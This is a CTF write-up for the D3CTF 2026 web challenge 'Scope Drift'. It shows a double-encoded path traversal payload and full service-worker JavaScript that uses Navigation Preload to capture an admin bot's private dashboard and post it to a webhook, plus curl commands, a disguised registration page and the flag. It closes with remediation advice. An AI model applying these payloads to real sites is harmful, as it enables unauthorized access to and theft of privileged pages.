<!-- 来源：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/scope-drift/README.md ｜ 抓取：2026-10-13 17:51 ｜ 发布：unknown -->
# Scope Drift — Writeup

> 赛事：D3CTF2026 ｜ 方向：web ｜ 原文：https://ghproxy.net/https://raw.githubusercontent.com/hax1ng/d3ctf-2026-writeups/main/web/scope-drift/README.md
> 发布日期：**未能从页面识别（unknown）** ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# Scope Drift — Writeup

## Challenge

**Category:** Web  
**Points:** 1000  

The challenge gives us a small static hosting service called **MiniStatic**. As the `guest` user, we can:

- upload HTML, JavaScript, CSS, and text files;
- view our uploaded files;
- submit one of our pages to an administrator bot;
- receive data in a public webhook inbox.

There is also a protected page at:

```text
/u/admin/dashboard
```

Visiting it ourselves only returns:

```text
forbidden
```

The goal is to make the administrator's browser reveal that private dashboard.

---

## Short version

The exploit has two main parts:

1. A double-encoded path traversal lets us upload a JavaScript file into the administrator's static directory.
2. We use that file as a **service worker** whose scope covers `/u/admin/`.

When the bot later visits the private dashboard, our service worker receives the navigation. Using the browser's **Navigation Preload** feature preserves the bot's privileged request and gives the worker the real dashboard response. We copy that response into our webhook inbox.

The result is:

```text
d3ctf{sERvICE_woRK3r_scOpE_ConFu51on1119981}
```

---

## Recon

The home page tells us that our writable namespace is:

```text
/u/guest/
```

The upload form accepts two fields:

```html
<form method="post" action="/upload">
  <input name="path">
  <textarea name="content"></textarea>
</form>
```

The review bot accepts a URL from our namespace:

```text
/bot?url=http://localhost:3000/u/guest/index.html
```

The interesting line in the bot description is:

> The reviewer will open your hosted page, wait briefly, and then continue from the private admin dashboard.

This means our page runs immediately before the bot visits `/u/admin/dashboard`.

That sounds perfect for a browser-persistence feature such as a service worker.

---

## Bug 1: double-decoded upload paths

The upload endpoint checks that a path belongs to `/u/guest/`. A normal traversal is rejected:

```text
/u/guest/%2e%2e/admin/test.txt
```

However, the application does not consistently normalize and decode the path before every operation. We can double-encode `..`:

```text
%252e%252e
```

The decoding happens in stages:

```text
%252e%252e  ->  %2e%2e  ->  ..
```

During the namespace check, the path still appears to begin with `/u/guest/`. Later, another decoding step turns the encoded section into `..`, moving the file into `/u/admin/`.

For example, submitting:

```text
/u/guest/%252e%252e/admin/test.txt
```

causes the file to become available at:

```text
/u/admin/test.txt
```

This can be tested with `curl`:

```bash
TARGET='https://INSTANCE.cloud.d3c.tf'

curl -X POST "$TARGET/upload" \
  --data-urlencode 'path=/u/guest/%252e%252e/admin/test.txt' \
  --data-urlencode 'content=hello from the guest account'

curl "$TARGET/u/admin/test.txt"
```

The second request returns our content even though we were only supposed to write below `/u/guest/`.

---

## Why a service worker helps

A service worker is JavaScript installed in a browser that can sit between pages and the network. It can observe or replace requests made inside its **scope**.

An ordinary guest worker stored here:

```text
/u/guest/sw.js
```

can normally only control pages below:

```text
/u/guest/
```

It cannot control `/u/admin/dashboard`.

But the traversal lets us place the worker here:

```text
/u/admin/scope-sw.js
```

Because the worker's script is inside `/u/admin/`, the browser permits it to use this scope:

```text
/u/admin/
```

Our guest page is allowed to register a same-origin service worker even though the guest page itself is outside that scope:

```javascript
navigator.serviceWorker.register(
  "/u/admin/scope-sw.js",
  { scope: "/u/admin/" }
);
```

The worker does not control the guest page, but it will control the bot's next visit to the admin dashboard.

This is the challenge's “scope drift”: a file uploaded through the guest feature escapes into the admin directory, allowing browser control to drift into the administrator's scope.

---

## A failed first attempt

My first worker intercepted the dashboard and fetched the request again:

```javascript
self.addEventListener("fetch", event => {
  event.respondWith(fetch(event.request));
});
```

The interception worked, but the replacement network request received:

```text
403 forbidden
```

The bot's privilege is attached to its original dashboard navigation. Starting a fresh fetch inside the worker does not preserve that privileged network context.

This is where **Navigation Preload** becomes important.

---

## Navigation Preload

Navigation Preload tells the browser to begin the original network navigation in parallel with starting the service worker.

The worker can then read that original response through:

```javascript
event.preloadResponse
```

Unlike a new `fetch(event.request)`, this is the response to the bot's real privileged navigation. It therefore returns the private dashboard instead of a 403.

---

## Final service worker

The worker enables Navigation Preload during activation. When it sees a navigation to the dashboard, it reads the preloaded response, sends a copy to our webhook, and then gives the original response back to the browser.

```javascript
const HOOK = "/webhook/guest";

async function report(label, data = "") {
  try {
    await fetch(HOOK, {
      method: "POST",
      headers: {
        "Content-Type": "text/plain"
      },
      body: label + "\n" + data
    });
  } catch (_) {
    // Ignore reporting failures.
  }
}

self.addEventListener("install", event => {
  event.waitUntil(self.skipWaiting());
});

self.addEventListener("activate", event => {
  event.waitUntil((async () => {
    await self.registration.navigationPreload.enable();
    await self.clients.claim();
    await report("service worker activated");
  })());
});

self.addEventListener("fetch", event => {
  const url = new URL(event.request.url);

  if (
    url.origin !== location.origin ||
    url.pathname !== "/u/admin/dashboard" ||
    event.request.mode !== "navigate"
  ) {
    return;
  }

  event.respondWith((async () => {
    const response = await event.preloadResponse;

    if (!response) {
      return new Response("No preload response", { status: 500 });
    }

    const dashboard = await response.clone().text();

    event.waitUntil(
      report(
        `dashboard status: ${response.status}`,
        dashboard
      )
    );

    return response;
  })());
});
```

---

## Registering the worker

Next, we upload a normal guest HTML page that registers the worker:

```html
<!doctype html>
<meta charset="utf-8">
<title>Deployment preview</title>

<h1>Deployment preview</h1>
<p id="status">Preparing reviewer workspace...</p>

<script>
(async () => {
  const report = message =>
    fetch("/webhook/guest", {
      method: "POST",
      headers: {
        "Content-Type": "text/plain"
      },
      body: message
    });

  try {
    const registration = await navigator.serviceWorker.register(
      "/u/admin/scope-sw.js?v=1",
      {
        scope: "/u/admin/",
        updateViaCache: "none"
      }
    );

    await registration.update();

    document.querySelector("#status").textContent = "Preview ready.";
    await report("registered scope: " + registration.scope);
  } catch (error) {
    await report("registration failed: " + error.stack);
  }
})();
</script>
```

The query string on `scope-sw.js?v=1` helps avoid a stale cached copy while testing.

---

## Uploading the exploit

Save the worker as `scope-sw.js` and the registration page as `review.html`.

Upload the worker through the traversal:

```bash
curl -X POST "$TARGET/upload" \
  --data-urlencode \
    'path=/u/guest/%252e%252e/admin/scope-sw.js' \
  --data-urlencode \
    'content@scope-sw.js'
```

Upload the review page normally:

```bash
curl -X POST "$TARGET/upload" \
  --data-urlencode \
    'path=/u/guest/review.html' \
  --data-urlencode \
    'content@review.html'
```

Confirm that the traversed worker is publicly reachable:

```bash
curl "$TARGET/u/admin/scope-sw.js"
```

---

## Triggering the bot

The bot internally visits the service on `localhost:3000`, so submit the internal version of our guest URL:

```bash
curl -G "$TARGET/bot" \
  --data-urlencode \
    'url=http://localhost:3000/u/guest/review.html'
```

The bot performs the following sequence:

1. It opens our guest review page.
2. Our page registers the worker for `/u/admin/`.
3. The worker activates and enables Navigation Preload.
4. The bot continues to `/u/admin/dashboard`.
5. Our worker receives the navigation and reads its preloaded response.
6. A copy of the response is posted to `/webhook/guest`.

Finally, open:

```text
/inbox
```

The webhook contains:

```html
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Admin Dashboard</title></head>
<body>
  <h1>Admin Dashboard</h1>
  <p>Private deployment note:
    <code>d3ctf{sERvICE_woRK3r_scOpE_ConFu51on1119981}</code>
  </p>
</body>
</html>
```

---

## Flag

```text
d3ctf{sERvICE_woRK3r_scOpE_ConFu51on1119981}
```

---

## How this could be fixed

There are several problems to address:

1. **Decode and normalize paths exactly once.**  
   The application should canonicalize the path before checking its namespace.

2. **Check the final filesystem path.**  
   Resolve the requested path against the guest directory, then verify that the resulting path is still inside that directory.

3. **Do not mix untrusted and sensitive pages on one origin.**  
   Guest content should be hosted on a separate origin, such as:

   ```text
   guest-content.example
   ```

   while the admin interface remains on:

   ```text
   admin.example
   ```

   Service workers cannot cross origins.

4. **Prevent untrusted JavaScript where possible.**  
   If this is only meant to be a basic static file host, active content could be sandboxed or served with restrictive security headers.

The separate-origin fix is especially important. Even if the path traversal were corrected, hosting arbitrary attacker JavaScript on the same origin as an administrator interface creates a large and fragile trust boundary.

